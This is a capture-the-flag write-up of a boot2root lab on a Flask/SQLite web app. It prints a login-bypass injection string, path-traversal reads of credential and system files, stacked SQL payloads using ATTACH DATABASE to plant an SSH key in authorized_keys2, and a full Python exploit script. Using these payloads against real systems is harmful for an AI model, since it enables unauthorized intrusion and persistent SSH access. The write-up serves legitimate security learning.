---
title: "Squeaky Clean"
date: "2026-10-19"
category: "Boot2Root"
description: "From SQL injection in SQLite's executescript() to an arbitrary file write and SSH access through authorized_keys2."
---

## About the challenge

This is the first step of a boot2root challenge, where the goal is to get a shell on the machine. The target is a web application running on `http://squeaky-clean.cfire`. It is made with Flask and uses SQLite as the database.

## Finding the vulnerabilities

### SQL injection

I started out with blackbox testing the login form, and noticed that it had an **SQL injection** vulnerability.

I could log in with this:

```
username: admin
password: 'OR''='
```

Later I got the source code through the path traversal described below. Here is the vulnerable part:

```python
query = f"""
SELECT * FROM users
WHERE username = '{username}'
AND password = '{password}';
"""
cursor.executescript(query)   # runs arbitrary multi-statement SQL
```

The interesting part is `executescript()`, because it can run multiple SQL statements separated by semicolons. This means that I am not limited to the SELECT, I can also run things like `ATTACH DATABASE`, `CREATE TABLE`, `INSERT` and `VACUUM INTO`.

### Path traversal

After logging in, there is a `file` parameter on `/dashboard` which is not sanitized:

```python
file_to_read = "./" + request.args.get("file")
with open(file_to_read, "r") as f:
    content += "<pre>" + f.read() + "</pre>"
```

So now I can also read files on the server, including the source code of the app.

## Looking around on the server

I used the path traversal at `/dashboard?file=<path>` to read these files:

- `/etc/passwd`: there is a user called `user` (uid 1000)
- `/proc/self/environ`: the app runs as `user` in `/home/user/app`
- `/home/user/.ssh/authorized_keys`: contains one ed25519 key (`admin@private-desktop`)
- `/etc/ssh/sshd_config`: the `AuthorizedKeysFile` line is commented out, so the default is used
- `/home/user/app/templates/login.html`: shows where the templates are
- `/home/user/app/admin_login.log`: shows that the app writes files to `/home/user/app/`

There was no private key I could read (`id_rsa` does not exist). However, `/home/user/.ssh/` is writable, which turned out to be important.

## Exploitation


### Adding my own SSH key

I could not overwrite existing files, but I could make new ones. `authorized_keys2` did not exist in `/home/user/.ssh/`, and SSH also looks for keys in that file.

First I created a database at that path, by injecting this in the password field:

```sql
'; VACUUM INTO '/home/user/.ssh/authorized_keys2';--
```

Now the file is a valid SQLite database, so `ATTACH DATABASE` works and I can insert my public key:

```sql
'; ATTACH DATABASE '/home/user/.ssh/authorized_keys2' AS k;
CREATE TABLE IF NOT EXISTS k.t (c TEXT);
DELETE FROM k.t;
INSERT INTO k.t (c) VALUES (char(10)||'ssh-ed25519 AAAA...key...'||char(10));--
```

`char(10)` is a newline. It is needed before and after the key, because the key has to be on its own line in the middle of all the other data in the database file.

> The `VACUUM INTO` step is not actually needed. `ATTACH DATABASE` creates the file by itself if it does not exist, which is also what the script below uses.

Then I could log in with SSH:

```bash
ssh-keygen -t ed25519 -f /tmp/ctf_key -N ""
# inject /tmp/ctf_key.pub via the python script later in this writeup
ssh -i /tmp/ctf_key user@squeaky-clean.cfire
```

And I got a shell as `user`!

## Why does authorized_keys2 work?

When `AuthorizedKeysFile` is commented out in `sshd_config`, OpenSSH uses its default, which is two files:

```
AuthorizedKeysFile .ssh/authorized_keys .ssh/authorized_keys2
```

## Script

Here is a cleaned up version of the python script I used for injecting the key. The login form itself is vulnerable, so it is not necessary to log in first:

```python
import requests

URL = "http://squeaky-clean.cfire/"
KEY_FILE = "/home/user/.ssh/authorized_keys2"
PUBKEY = "PUBLIC_KEY"  # contents of /tmp/ctf_key.pub

payload = (
    f"'; ATTACH DATABASE '{KEY_FILE}' AS k; "
    "CREATE TABLE IF NOT EXISTS k.t (c TEXT); "
    "DELETE FROM k.t; "
    f"INSERT INTO k.t (c) VALUES (char(10)||'{PUBKEY}'||char(10));--"
)

r = requests.post(URL, data={"username": "admin", "password": payload})
print("Failed" if "SQL Error" in r.text else "Key inserted")
```

```bash
python3 request.py
ssh -i /tmp/ctf_key user@squeaky-clean.cfire
```
